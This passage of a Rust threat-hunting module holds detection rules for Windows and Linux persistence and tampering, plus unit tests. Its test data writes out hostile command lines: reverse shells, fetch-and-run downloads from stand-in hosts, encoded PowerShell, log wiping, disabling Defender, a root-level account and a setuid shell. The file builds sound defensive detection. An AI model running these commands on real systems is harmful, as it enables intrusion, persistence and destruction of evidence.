            is_windows(r) && name.len() >= 5 && name != "service" && !NEAR_NAMES_OF_REAL_PROGRAMS.contains(&name) && r.image_ext == ".exe" && !SYSTEM_BINARY_NAMES.contains(&r.image_name.as_str()) && SYSTEM_BINARY_NAMES.iter().any(|known| stem(known).len() >= 5 && one_letter_away(name, stem(known)))
        },
    },
    Rule {
        id: "H1022",
        attack: "T1068",
        level: Level::Medium,
        title: "Driver known for being brought along and abused",
        check: |r| is_windows(r) && ABUSED_DRIVERS.contains(&r.image_name.as_str()),
    },
    Rule {
        id: "H1023",
        attack: "T1546.015",
        level: Level::High,
        title: "COM object served by the scriptlet runtime",
        check: |r| is_windows(r) && matches!(r.technique.as_str(), "com_object_hijacking" | "com_treatas_redirect") && r.image_name == "scrobj.dll",
    },
    Rule {
        id: "H2024",
        attack: "T1496",
        level: Level::High,
        title: "Name of a known Linux malware family",
        check: |r| is_linux(r) && (LINUX_MALWARE_NAMES.contains(&r.image_name.as_str()) || LINUX_MALWARE_NAMES.contains(&stem(&r.image_name))),
    },
    Rule {
        id: "H2025",
        attack: "T1543.002",
        level: Level::High,
        title: "systemd generator that no package ships",
        check: |r| is_linux(r) && r.technique == "systemd:generator" && any(&r.image, &["/etc/systemd/", "/run/systemd/", "/usr/local/"]),
    },
    Rule {
        id: "H2026",
        attack: "T1021.004",
        level: Level::Medium,
        title: "A second SSH server, or one given its own keys or port",
        check: |r| is_linux(r) && r.image_name == "sshd" && any(&r.command_lower, &["-o port=", " -p ", "authorizedkeysfile=", "permitrootlogin=yes", " -f /"]),
    },
    Rule {
        id: "H2027",
        attack: "T1098.004",
        level: Level::High,
        title: "SSH key with the comment of a known botnet",
        check: |r| is_linux(r) && r.technique == "ssh:authorized_key" && any(&r.raw_lower, &["comment: mdrfckr"]),
    },
    Rule {
        id: "H2028",
        attack: "T1098.004",
        level: Level::Medium,
        title: "SSH key in the home of a service account",
        check: |r| is_linux(r) && r.technique == "ssh:authorized_key" && any(&r.location, &["/var/www/", "/var/lib/", "/var/spool/", "/srv/", "/usr/sbin/", "/nonexistent/", "/var/run/", "/bin/.ssh"]) && !r.location.contains("/var/lib/gitolite") && !r.location.contains("/var/lib/git/"),
    },
    Rule {
        id: "H2029",
        attack: "T1574.007",
        level: Level::Medium,
        title: "Shell profile puts a scratch or relative folder first in PATH",
        check: |r| is_linux(r) && r.technique == "shell:path_environment_hijack",
    },
    Rule {
        id: "H1024",
        attack: "T1546.007",
        level: Level::Medium,
        title: "netsh helper that is not one of the system's",
        check: |r| is_windows(r) && r.technique == "netsh_helper_dll" && !r.image_name.is_empty() && !NETSH_HELPERS.contains(&r.image_name.as_str()),
    },
    Rule {
        id: "H2031",
        attack: "T1543.002",
        level: Level::Medium,
        title: "Service unit made on the machine that runs a script",
        // A unit in `/etc/systemd/system` is nobody's package: the administrator
        // wrote it, or whoever was the administrator that day. One that gives a
        // script to an interpreter (`/usr/bin/env php /usr/local/x/cluster.php`)
        // runs what no package ships either.
        check: |r| {
            // (a link in `multi-user.target.wants` is how a unit is enabled, its own or a package's: not a unit)
            is_linux(r) && r.technique == "systemd:service" && r.location.strip_prefix("/etc/systemd/system/").is_some_and(|unit| !unit.contains('/')) && {
                let mut words = r.command_lower.split_whitespace().map(|w| w.trim_matches(['-', '@', '+', '!', ':', '"', '\'']));
                let first = words.next().unwrap_or("");
                let name = |w: &str| w.rsplit('/').next().unwrap_or("").to_string();
                let program = if name(first) == "env" { words.find(|w| !w.contains('=') && !w.starts_with('-')).map(name).unwrap_or_default() } else { name(first) };
                let stem = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
                ["php", "python", "perl", "ruby", "node", "nodejs", "lua", "sh", "bash", "dash", "zsh", "ksh"].contains(&stem)
            }
        },
    },
    Rule {
        id: "H1026",
        attack: "T1036.005",
        level: Level::Medium,
        title: "In a system folder under a name Windows does not ship",
        // Whoever is an administrator can write to System32, and what is put there
        // looks like the system's by its folder alone. The drivers of a machine's
        // hardware are there by the dozen under their makers' names: not those.
        check: |r| {
            is_windows(r)
                && runs_code(r)
                && matches!(r.family, DirFamily::System32 | DirFamily::SysWow64 | DirFamily::WindowsDir)
                && r.image_ext != ".sys"
                && !r.image.to_lowercase().contains("\\drivers\\")
                && !r.image.to_lowercase().contains("\\driverstore\\")
                // (the icons of installed products, which Windows Installer keeps under its own folder)
                && !r.image.to_lowercase().contains("\\windows\\installer\\")
                && super::known_good::name_windows_does_not_ship(r)
        },
    },
    Rule {
        id: "H1025",
        attack: "T1134.001",
        level: Level::High,
        title: "Service that writes its name to a named pipe (getsystem)",
        // What Meterpreter and Cobalt Strike install to become SYSTEM: a service whose
        // command is `cmd /c echo <x> > \\.\pipe\<x>`, or a library started with
        // `rundll32 <dll>,a /p:<x>`; the service is deleted as soon as it has run.
        check: |r| {
            is_windows(r) && {
                let cmd = plain(&r.command_lower);
                (cmd.contains("\\\\.\\pipe\\") && cmd.contains("echo ") && cmd.contains('>')) || (cmd.contains("rundll32") && cmd.contains(",a /p:"))
            }
        },
    },
    Rule {
        id: "H2030",
        attack: "T1546.004",
        level: Level::Medium,
        title: "Shell profile sources a hidden file",
        check: |r| {
            let words: Vec<&str> = r.command_lower.split_whitespace().collect();
            is_linux(r) && r.technique.starts_with("shell:") && words.windows(2).any(|w| matches!(w[0], "." | "source") && w[1].contains("/.") && !w[1].contains("/.config/") && !w[1].contains("/.local/"))
        },
    },
    Rule {
        id: "H3017",
        attack: "T1218",
        level: Level::Medium,
        title: "Command line names a file in a scratch folder",
        check: |r| !is_browser_technique(r) && !r.image.is_empty() && !r.family.is_scratch() && names_a_scratch_file(r),
    },
    Rule {
        id: "H3018",
        attack: "T1572",
        level: Level::High,
        title: "Reverse SSH tunnel",
        // (`-R port:host:port`: a port of this machine given to whoever is at the other end)
        check: |r| {
            !is_browser_technique(r) && tokens(&r.command_lower).any(|t| matches!(stem(t.rsplit(['\\', '/']).next().unwrap_or(t)), "ssh" | "plink" | "autossh")) && {
                let mut words = r.command_lower.split_whitespace();
                while let Some(w) = words.next() {
                    let forward = if w == "-r" { words.next().unwrap_or("") } else { w.strip_prefix("-r").unwrap_or("") };
                    if forward.split(':').count() >= 3 && forward.split(':').any(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit())) {
                        return true;
                    }
                }
                false
            }
        },
    },
    Rule {
        id: "H2023",
        attack: "T1564.001",
        level: Level::Medium,
        title: "Hidden file or folder in the path of what runs",
        // (a hidden folder outside the system tree is already the family `Hidden`:
        // this is the hidden name itself, and the hidden folder under /usr or /lib)
        // (insserv keeps the order of the init scripts in `/etc/init.d/.depend.*` and `.legacy-bootordering`)
        check: |r| {
            is_linux(r)
                && runs_code(r)
                && r.family != DirFamily::Hidden
                && r.image.starts_with('/')
                && r.image_name != ".placeholder"
                && !(r.image.starts_with("/etc/init.d/.depend.") || r.image == "/etc/init.d/.legacy-bootordering")
                && r.image.split('/').any(|part| part.len() > 1 && part.starts_with('.') && part != "..")
        },
    },
    Rule {
        id: "H3016",
        attack: "T1105",
        level: Level::Medium,
        title: "Asks an address on the network",
        check: |r| {
            !is_browser_technique(r)
                && fetches(&r.command_lower)
                && !fetched_is_kept_or_run(&r.command_lower)
                // (thrown away, or only looked at: a health check)
                && !any(&r.command_lower, &["/dev/null", "--spider", "--head", " -i "])
        },
    },
];

pub fn matching(row: &Row) -> Vec<&'static Rule> {
    RULES.iter().chain(LATER).filter(|r| r.matches(row)).collect()
}

/// Every rule of the catalogue, by id.
pub fn all() -> Vec<&'static Rule> {
    let mut every: Vec<&'static Rule> = RULES.iter().chain(LATER).collect();
    every.sort_by_key(|r| r.id);
    every
}

pub fn by_id(id: &str) -> Option<&'static Rule> {
    RULES.iter().chain(LATER).find(|r| r.id == id)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::Event;
    use crate::hunt::normalize::normalize;

    fn row(artifact: &str, cmd: &str) -> Row {
        let e = Event {
            timestamp: "2026-10-28 12:00:00.000".into(),
            computer: "H".into(),
            artifact: artifact.into(),
            event_id: 0,
            pid: 0,
            subject_username: "User".into(),
            target_username: "User".into(),
            processname: String::new(),
            commandline: Some(cmd.into()),
            source_file: "where".into(),
            ..Default::default()
        };
        normalize(0, &e)
    }

    /// Writing the output of a job to a log is not clearing logs; emptying a log is.
    #[test]
    fn output_sent_to_a_log_is_not_tampering_and_a_log_emptied_is() {
        const CRON: &str = "linux:cron:user_spool";
        for cmd in ["User Cron 0 3 * * *: /usr/local/bin/backup.sh >> /var/log/backup.log 2>&1", "User Cron 0 3 * * *: /usr/local/bin/backup.sh > /var/log/backup.log", "User Cron 0 3 * * *: ls -l -p /srv > /var/log/listing"] {
            assert!(!ids(CRON, cmd).contains(&"H3010"), "{cmd}: {:?}", ids(CRON, cmd));
        }
        for cmd in ["User Cron @reboot: cat /dev/null > /var/log/auth.log", "User Cron @reboot: : > /var/log/syslog", "User Cron @reboot: echo > /var/log/wtmp", "User Cron @reboot: truncate -s 0 /var/log/messages", "User Cron @reboot: rm -rf /var/log/audit"] {
            assert!(ids(CRON, cmd).contains(&"H3010"), "{cmd}: {:?}", ids(CRON, cmd));
        }
    }

    /// `-Encoding utf8` is how PowerShell is told to write a file, and
    /// `about:blank` is a page: neither hides anything.
    #[test]
    fn an_encoding_of_a_file_and_a_blank_page_are_not_a_payload() {
        const TASK: &str = "windows:persistence:scheduled_task";
        const RUN: &str = "windows:persistence:registry_run_key";
        let listing = r#"powershell -NoProfile -Command "Get-Service | Out-File C:\Logs\s.txt -Encoding utf8""#;
        assert!(!ids(TASK, listing).contains(&"H3006"), "{:?}", ids(TASK, listing));
        assert!(!ids(RUN, "iexplore.exe -k about:blank").contains(&"H1003"), "{:?}", ids(RUN, "iexplore.exe -k about:blank"));
        // what they stood beside still fires
        assert!(ids(RUN, "powershell -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0A").contains(&"H3006"));
        assert!(ids(RUN, r#"mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")"#).contains(&"H1003"));
    }

    /// A job that deletes old files of a scratch folder does not run them.
    #[test]
    fn a_cleanup_of_a_scratch_folder_does_not_run_what_it_deletes() {
        const CRON: &str = "linux:cron:user_spool";
        for cmd in ["User Cron: find /tmp/ -type f -mtime +7 -delete", "User Cron: /usr/sbin/tmpreaper 7d /tmp/"] {
            assert!(!ids(CRON, cmd).contains(&"H3017"), "{cmd}: {:?}", ids(CRON, cmd));
        }
    }

    #[test]
    fn a_tool_or_a_parameter_is_read_as_a_word_and_not_inside_another() {
        const CRON: &str = "linux:cron:user_spool";
        const RUN: &str = "windows:persistence:registry_run_key";
        // rsync over ssh, a sync by checksum and a listing are not netcat
        for cmd in ["User Cron 0 3 * * *: rsync -e ssh /srv/data backup@10.0.0.5:/data", "User Cron 0 3 * * *: rsync -c /srv/a /srv/b", "User Cron 0 3 * * *: ls -l -p /srv > /var/log/listing"] {
            assert!(!ids(CRON, cmd).contains(&"H3005"), "{cmd}");
        }
        for cmd in ["User Cron * * * * *: nc -e /bin/sh 10.0.0.5 4444", "User Cron * * * * *: /usr/bin/ncat 10.0.0.5 4444 -e /bin/bash", "User Cron @reboot: nc -l -p 4444", "User Cron * * * * *: telnet 10.0.0.5 4444 | /bin/sh | telnet 10.0.0.5 4445"] {
            assert!(ids(CRON, cmd).contains(&"H3005"), "{cmd}");
        }
        assert!(ids(RUN, r"C:\ProgramData\nc.exe -e cmd.exe 10.0.0.5 4444").contains(&"H3005"));
        // the launcher of a packaged program names a protocol, not PowerShell's encoded command
        assert!(!ids(RUN, r#"C:\Program Files\Vendor\App\App.Launcher.exe "----ms-protocol:ms-encodedlaunch:App?ContractId=Windows.StartupTask&TaskId=App""#).contains(&"H3006"));
        for cmd in ["powershell -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0A", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0A", "cmd /c powershell -e SQBFAFgAIAAoAE4AZQB3AC0A"] {
            assert!(ids(RUN, cmd).contains(&"H3006"), "{cmd}");
        }
        // joining a cluster and replacing a file are not obfuscation; in PowerShell they are how a word is hidden
        assert!(!ids("windows:persistence:windows_service", r#""C:\Program Files\Consul\consul.exe" agent -retry-join 10.0.0.5"#).contains(&"H3006"));
        assert!(!ids("linux:systemd:service", "/usr/bin/consul agent -retry-join 10.0.0.5 -config-dir=/etc/consul.d").contains(&"H3006"));
        assert!(ids(RUN, "powershell -c \"&(('i','e','x') -join '') $x\"").contains(&"H3006"));
        assert!(ids(RUN, "powershell -c \"$a='IxEX' -replace 'x',''; & $a $b\"").contains(&"H3006"));
    }

    #[test]
    fn powershell_without_a_profile_is_not_hidden_nor_a_bypass() {
        const TASK: &str = "windows:persistence:scheduled_task";
        assert!(!ids(TASK, r"powershell.exe -NoProfile -File C:\Program Files\Vendor\job.ps1").contains(&"H1002"));
        assert!(!ids(TASK, r"powershell.exe -NoProfile -NonInteractive -File C:\Program Files\Vendor\job.ps1").contains(&"H1002"));
        assert!(ids(TASK, r"powershell.exe -NoProfile -WindowStyle Hidden -File C:\Program Files\Vendor\job.ps1").contains(&"H1002"));
        assert!(ids(TASK, r"powershell.exe -nop -ep bypass -File C:\Program Files\Vendor\job.ps1").contains(&"H1002"));
    }

    #[test]
    fn a_script_is_graded_by_the_folder_it_runs_from() {
        const TASK: &str = "windows:persistence:scheduled_task";
        // a folder users write to: high
        let user = ids(TASK, r"powershell.exe -File C:\Users\bob\AppData\Roaming\upd.ps1");
        assert!(user.contains(&"H1009") && !user.contains(&"H1027"), "{user:?}");
        assert_eq!(by_id("H1009").unwrap().level, Level::High);
        // a folder of somebody's own, or the root of a drive: medium
        for cmd in [r"powershell.exe -File D:\jobs\backup.ps1", r"C:\Scripts\sync.cmd", r"wscript.exe C:\run.vbs"] {
            let i = ids(TASK, cmd);
            assert!(i.contains(&"H1027") && !i.contains(&"H1009"), "{cmd}: {i:?}");
        }
        assert_eq!(by_id("H1027").unwrap().level, Level::Medium);
        // installed with a program: neither
        let installed = ids(TASK, r"wscript.exe C:\Program Files\Vendor\run.vbs");
        assert!(!installed.contains(&"H1009") && !installed.contains(&"H1027"), "{installed:?}");
        // the two read one fact, the folder: they are counted once
        assert!(READS_THE_FOLDER.contains(&"H1027"));
    }

    #[test]
    fn names_and_places_of_real_software_are_not_taken_for_a_disguise() {
        // Office's licensing service, one letter away from Windows' own
        assert!(!ids("windows:persistence:windows_service", r#""C:\Program Files\Common Files\Microsoft Shared\OfficeSoftwareProtectionPlatform\OSPPSVC.EXE""#).contains(&"H1021"));
        assert!(ids("windows:persistence:windows_service", r"C:\ProgramData\svch0st.exe").contains(&"H1021"));
        // the file a BITS job downloads has the name its server gave it
        assert!(!ids("windows:persistence:bits_job", "http://edgedl.example.net/edgedl/diffgen/1f8a9c0b7d6e5f4a3b2c1d0e9f8a7b6c").contains(&"H3013"));
        assert!(ids("windows:persistence:bits_job", r"C:\ProgramData\1f8a9c0b7d6e5f4a.exe").contains(&"H3013"), "what a job runs when it ends is still read");
        // a program installed for one user that serves its own class
        let own = ids("windows:persistence:com_object_hijacking", r#""C:\Users\bob\AppData\Local\Programs\Vendor\Drive\Drive.exe" -ToastActivated"#);
        assert!(!own.contains(&"H1008") && own.contains(&"H3002"), "{own:?}");
        assert!(ids("windows:persistence:com_object_hijacking", r"C:\Users\bob\AppData\Roaming\x\payload.dll").contains(&"H1008"), "a library in a profile is still said");
        // the icons Windows Installer keeps of a product
        assert!(!ids("windows:persistence:registry_run_key", r"C:\Windows\Installer\{90160000-000F-0000-1000-0000000FF1CE}\vendorapp.exe").contains(&"H1026"));
        assert!(ids("windows:persistence:windows_service", r"C:\Windows\System32\coreupdater.exe").contains(&"H1026"));
    }

    fn ids(artifact: &str, cmd: &str) -> Vec<&'static str> {
        matching(&row(artifact, cmd)).iter().map(|r| r.id).collect()
    }

    #[test]
    fn catalogue_ids_are_unique_and_prefixed() {
        let mut seen = std::collections::HashSet::new();
        for r in RULES {
            assert!(seen.insert(r.id), "duplicate {}", r.id);
            assert!(r.id.starts_with("H1") || r.id.starts_with("H2") || r.id.starts_with("H3"), "{}", r.id);
            assert!(r.attack.starts_with('T'), "{}", r.id);
            assert!(!r.title.is_empty());
        }
        assert!(RULES.len() >= 50);
    }

    #[test]
    fn stock_run_entries_trigger_nothing() {
        assert!(ids("windows:persistence:registry_run_key", "C:\\Windows\\system32\\SecurityHealthSystray.exe").is_empty());
        assert!(ids("windows:persistence:windows_service", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p").is_empty());
        assert!(ids("windows:persistence:winlogon_shell_property", "explorer.exe").is_empty());
        assert!(ids("windows:persistence:winlogon_userinit_property", "C:\\Windows\\system32\\userinit.exe,").is_empty());
        assert!(ids("windows:persistence:safeboot_alternateshell", "cmd.exe").is_empty());
        assert!(ids("windows:persistence:lsa_packages", "msv1_0").is_empty());
        assert!(ids("linux:cron:system_job", "System Cron: cd / && run-parts --report /etc/cron.hourly (File: /etc/crontab)").is_empty());
        assert!(ids("linux:systemd:service", "Systemd Unit: ssh.service (Desc: OpenBSD Secure Shell server, Exec: /usr/sbin/sshd -D $SSHD_OPTS)").is_empty());
        assert!(ids("linux:shell:profile_d", "/etc/profile.d/bash_completion.sh [line 1]: alias ls='ls --color=auto'").is_empty());
    }

    #[test]
    fn lolbin_remote() {
        assert!(ids("windows:persistence:registry_run_key", "mshta http://evil.example/a.hta").contains(&"H1001"));
        assert!(ids("windows:persistence:registry_run_key", "regsvr32 /s /n /u /i:https://x/a.sct scrobj.dll").contains(&"H1001"));
        assert!(!ids("windows:persistence:registry_run_key", "\"C:\\Program Files\\App\\app.exe\" --url https://vendor.example").contains(&"H1001"));
    }

    #[test]
    fn powershell_flags() {
        let i = ids("windows:persistence:scheduled_task", "powershell.exe -nop -w hidden -enc SQBFAFgA");
        assert!(i.contains(&"H1002"));
        assert!(i.contains(&"H3006"));
        assert!(ids("windows:persistence:scheduled_task", "powershell.exe -File C:\\Scripts\\backup.ps1").iter().all(|x| *x != "H1002" && *x != "H3006"));
    }

    #[test]
    fn rundll32_hosts() {
        assert!(ids("windows:persistence:registry_run_key", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";eval(...)").contains(&"H1003"));
        assert!(ids("windows:persistence:registry_run_key", "rundll32 url.dll,OpenURL C:\\x.hta").contains(&"H1003"));
        assert!(!ids("windows:persistence:registry_run_key", "rundll32.exe C:\\Windows\\system32\\dfdts.dll,DfdGetDefaultPolicyAndSMART").contains(&"H1003"));
    }

    #[test]
    fn masquerading() {
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\Public\\svchost.exe").contains(&"H1004"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\ProgramData\\lsass.exe").contains(&"H1004"));
        assert!(!ids("windows:persistence:registry_run_key", "C:\\Windows\\explorer.exe").contains(&"H1004"));
        assert!(!ids("windows:persistence:winlogon_shell_property", "explorer.exe").contains(&"H1004"));
    }

    #[test]
    fn winlogon() {
        assert!(ids("windows:persistence:winlogon_shell_property", "explorer.exe, C:\\Users\\Public\\x.exe").contains(&"H1005"));
        assert!(ids("windows:persistence:winlogon_shell_property", "C:\\ProgramData\\shell.exe").contains(&"H1005"));
        assert!(ids("windows:persistence:winlogon_userinit_property", "C:\\Windows\\system32\\userinit.exe, C:\\x\\y.exe").contains(&"H1005"));
    }

    #[test]
    fn debuggers() {
        assert!(ids("windows:persistence:image_file_execution_options", "C:\\Windows\\system32\\cmd.exe").contains(&"H1006"));
        assert!(ids("windows:persistence:image_file_execution_options", "\"C:\\Program Files\\Tools\\dbg.exe\" -p").contains(&"H1007"));
        assert!(ids("windows:persistence:image_file_execution_options", "\"C:\\Program Files (x86)\\Microsoft Visual Studio\\vsjitdebugger.exe\" -p %ld -e %ld").is_empty());
        assert!(ids("windows:persistence:silent_process_exit_monitor", "C:\\Users\\bob\\AppData\\Roaming\\m.exe").contains(&"H1006"));
    }

    #[test]
    fn dll_slots() {
        assert!(ids("windows:persistence:appinit_dlls", "C:\\Users\\bob\\AppData\\Roaming\\hook.dll").contains(&"H1008"));
        // a native module of IIS outside the folders IIS installs its modules in
        assert!(ids("windows:persistence:iis_module", "C:\\ProgramData\\iis\\cache64.dll").contains(&"H1008"));
        assert!(!ids("windows:persistence:iis_module", "%windir%\\System32\\inetsrv\\cachuri.dll").contains(&"H1008"));
        assert!(!ids("windows:persistence:iis_module", "System.Web.Security.FormsAuthenticationModule").contains(&"H1008"));
        assert!(ids("windows:persistence:com_object_hijacking", "C:\\Users\\bob\\AppData\\Local\\x\\x.dll").contains(&"H1008"));
        assert!(!ids("windows:persistence:print_monitor_dll", "localspl.dll").contains(&"H1008"));
        assert!(!ids("windows:persistence:shell_extension___bho", "C:\\Program Files\\7-Zip\\7-zip.dll").contains(&"H1008"));
    }

    #[test]
    fn scripts_and_extensions() {
        assert!(ids("windows:persistence:registry_run_key", "wscript.exe C:\\Users\\bob\\AppData\\Roaming\\a.vbs").contains(&"H1009"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\bob\\Downloads\\invoice.pdf.exe").contains(&"H1010"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\bob\\x.txt:evil.exe").contains(&"H1011"));
        assert!(ids("windows:persistence:registry_run_key", "rundll32 C:\\ProgramData\\cache.dat,Entry").contains(&"H1014"));
        assert!(ids("windows:persistence:registry_run_key", "\\\\srv\\share\\upd.exe").contains(&"H1013"));
    }

    #[test]
    fn rare_slots() {
        assert!(ids("windows:persistence:service_failure_command", "cmd /c C:\\x.bat").contains(&"H1012"));
        assert!(!ids("windows:persistence:safeboot_alternateshell", "cmd.exe").contains(&"H1012"));
        assert!(!ids("windows:persistence:screensaver", "C:\\Windows\\system32\\scrnsave.scr").contains(&"H1012"));
        assert!(ids("windows:persistence:screensaver", "C:\\Users\\bob\\x.scr").contains(&"H1012"));
    }

    #[test]
    fn system_task_from_user_folder() {
        let e = Event {
            timestamp: String::new(),
            computer: "H".into(),
            artifact: "windows:persistence:scheduled_task".into(),
            event_id: 0,
            pid: 0,
            subject_username: "System".into(),
            target_username: "System".into(),
            processname: String::new(),
            commandline: Some("C:\\ProgramData\\upd\\upd.exe".into()),
            source_file: "\\Upd".into(),
            ..Default::default()
        };
        let r = normalize(0, &e);
        assert!(matching(&r).iter().any(|x| x.id == "H1015"));
    }

    #[test]
    fn browser_rules_windows() {
        assert!(ids("windows:persistence:browser_extension", "chrome abcdef [force-installed by policy] update_url=https://evil.example/u.xml").contains(&"H1017"));
        assert!(ids("windows:persistence:browser_extension", "chrome abcdef \"X\" v1 [unpacked (developer mode), path C:\\x] permissions=<all_urls>").contains(&"H1018"));
        assert!(ids("windows:persistence:browser_extension", "chrome abcdef \"X\" v1 [store] permissions=cookies").contains(&"H1019"));
        assert!(ids("windows:persistence:browser_extension", "chrome abcdef \"X\" v1 [store]").is_empty());
    }

    #[test]
    fn linux_high_rules() {
        assert!(ids("linux:rootkit:ld_so_preload", "Preloaded Dynamic Library: /lib/x.so").contains(&"H2001"));
        assert!(ids("linux:pam:permit_bypass", "PAM Bypass [/etc/pam.d/sshd line 1]: auth sufficient pam_permit.so").contains(&"H2002"));
        assert!(ids("linux:pam:custom_module_path", "PAM [/etc/pam.d/common-auth line 1]: auth required /tmp/x.so").contains(&"H2003"));
        assert!(ids("linux:ssh:force_command", "sshd_config [line 3]: ForceCommand /opt/x").contains(&"H2004"));
        assert!(ids("linux:process:deleted_binary_in_memory", "Executing Binary Link: /tmp/x (deleted)").contains(&"H2014"));
        assert!(ids("linux:modprobe:install_command", "Modprobe Install Hook [/etc/modprobe.d/x.conf line 1]: install usb /tmp/x.sh").contains(&"H2011"));
        assert!(ids("linux:modprobe:install_command", "Modprobe Install Hook [/etc/modprobe.d/x.conf line 1]: install dccp /bin/true").contains(&"H2012"));
        assert!(ids("linux:apt:package_hook", "APT Hook [/etc/apt/apt.conf.d/99x line 1]: APT::Update::Pre-Invoke {\"/opt/.x/run\";};").contains(&"H2013"));
    }

    #[test]
    fn linux_shell_hooks() {
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: alias sudo='/tmp/.s/sudo'").contains(&"H2015"));
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: export LD_PRELOAD=/tmp/x.so").contains(&"H2015"));
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: alias ls='/tmp/ls'").contains(&"H2016"));
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: export HISTFILE=/dev/null").contains(&"H2016"));
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: alias ls='ls --color=auto'").is_empty());
        assert!(ids("linux:shell:bashrc", "/home/u/.bashrc [line 9]: alias grep='grep --color=auto'").is_empty());
    }

    #[test]
    fn linux_sudoers() {
        assert!(ids("linux:sudoers:nopasswd", "Sudoers [/etc/sudoers line 2]: bob ALL=(ALL) NOPASSWD: ALL").contains(&"H2009"));
        assert!(!ids("linux:sudoers:nopasswd", "Sudoers [/etc/sudoers.d/90-cloud-init-users line 2]: ubuntu ALL=(ALL) NOPASSWD:ALL").contains(&"H2009"));
        assert!(ids("linux:sudoers:defaults_override", "Sudoers Defaults [/etc/sudoers line 1]: Defaults !syslog").contains(&"H2010"));
        assert!(ids("linux:sudoers:defaults_override", "Sudoers Defaults [/etc/sudoers line 1]: Defaults env_reset").is_empty());
    }

    #[test]
    fn linux_cron_and_daemons() {
        assert!(ids("linux:cron:user_spool", "User Cron * * * * *: /home/u/x.sh").contains(&"H2006"));
        assert!(!ids("linux:cron:user_spool", "User Cron 0 3 * * *: /home/u/x.sh").contains(&"H2006"));
        assert!(ids("linux:systemd:service", "Systemd Unit: k.service (Desc: x, Exec: /tmp/kworker)").contains(&"H2007"));
        assert!(!ids("linux:systemd:service", "Systemd Unit: k.service (Desc: x, Exec: /usr/sbin/sshd)").contains(&"H2007"));
        assert!(!ids("linux:sysv:init_script", "SysV Init Script: /etc/init.d/cron (41 lines)").contains(&"H2007"), "an init script is named after its daemon");
        assert!(ids("linux:udev:run_action", "Udev [/etc/udev/rules.d/x.rules line 1]: ACTION==\"add\", RUN+=\"/bin/sh -c '/tmp/x'\"").contains(&"H2021"));
        assert!(ids("linux:cron:system_job", "System Cron: chmod +x /opt/x && nohup /opt/x & (File: /etc/cron.d/x)").contains(&"H2008"));
    }

    #[test]
    fn shared_rules() {
        assert!(ids("linux:cron:system_job", "System Cron: curl -s http://x/a.sh | bash (File: /etc/cron.d/x)").contains(&"H3004"));
        assert!(ids("windows:persistence:registry_run_key", "cmd /c certutil -urlcache -split -f http://x/a.exe C:\\x.exe").contains(&"H3004"));
        assert!(ids("linux:cron:user_spool", "User Cron: @reboot bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").contains(&"H3005"));
        assert!(ids("linux:cron:user_spool", "User Cron: @reboot nc -e /bin/sh 10.0.0.1 4444").contains(&"H3005"));
        assert!(ids("linux:cron:user_spool", "User Cron: @reboot echo aGk= | base64 -d | sh").contains(&"H3006"));
        assert!(ids("windows:persistence:windows_service", "C:\\Tools\\mimikatz.exe").contains(&"H3007"));
        assert!(ids("linux:systemd:service", "Systemd Unit: c.service (Desc: x, Exec: /opt/chisel client 1.2.3.4:443 R:socks)").contains(&"H3007"));
        assert!(!ids("windows:persistence:windows_service", "C:\\Program Files\\sync\\sync.exe").contains(&"H3007"));
        assert!(ids("windows:persistence:windows_service", "\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --service").contains(&"H3008"));
        assert!(ids("linux:cron:user_spool", "User Cron 0 * * * *: rclone sync /data remote:bucket").contains(&"H3009"));
        assert!(ids("windows:persistence:scheduled_task", "powershell Set-MpPreference -DisableRealtimeMonitoring $true").contains(&"H3010"));
        assert!(ids("linux:boot:rc_local", "rc.local [line 2]: setenforce 0").contains(&"H3010"));
        assert!(ids("windows:persistence:registry_run_key", "cmd /c reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe").contains(&"H3011"));
        assert!(ids("linux:cron:system_job", "System Cron: useradd -ou 0 -g 0 sys (File: /etc/cron.d/x)").contains(&"H3011"));
        assert!(ids("linux:cron:system_job", "System Cron: chmod u+s /bin/bash (File: /etc/cron.d/x)").contains(&"H3012"));
        assert!(ids("windows:persistence:scheduled_task", "powershell -c \"iwr http://x/a.ps1 | iex\"").contains(&"H3004"));
        assert!(ids("windows:persistence:scheduled_task", "powershell -c \"irm http://x/a.ps1 | iex\"").contains(&"H3006"));
    }

    /// Rows seen on a stock Ubuntu host during calibration: none of them is known-bad.
    #[test]
    fn stock_ubuntu_rows_do_not_fire_high_rules() {
        let quiet = [
            ("linux:systemd:service", "Systemd Unit: grub-common.service (Desc: Record successful boot for GRUB, Exec: /bin/sh -c 'if grub-editenv /boot/grub/grubenv list | grep -q initrdless_boot_fallback_triggered=1; then echo \"grub: GRUB_FORCE_PARTUUID set, initrdless boot paniced, fallback triggered.\"; fi')"),
            ("linux:systemd:service", "Systemd Unit: cloud-init-hotplugd.service (Desc: Cloud-init: Hotplug Hook, Exec: /bin/bash -c 'read args <&3; echo \"args=$args\"; exec /usr/bin/cloud-init devel hotplug-hook $args; exit 0')"),
            ("linux:udev:run_action", "Udev [69-md-clustered-confirm-device.rules line 18]: ENV{.md.newdevice}!=\"\", RUN+=\"/sbin/mdadm --manage $env{DEVNAME} --cluster-confirm $env{RAID_DISK}:$env{.md.newdevice}\""),
            ("linux:udev:run_action", "Udev [80-drivers.rules line 5]: ENV{MODALIAS}==\"?*\", RUN{builtin}+=\"kmod load $env{MODALIAS}\""),
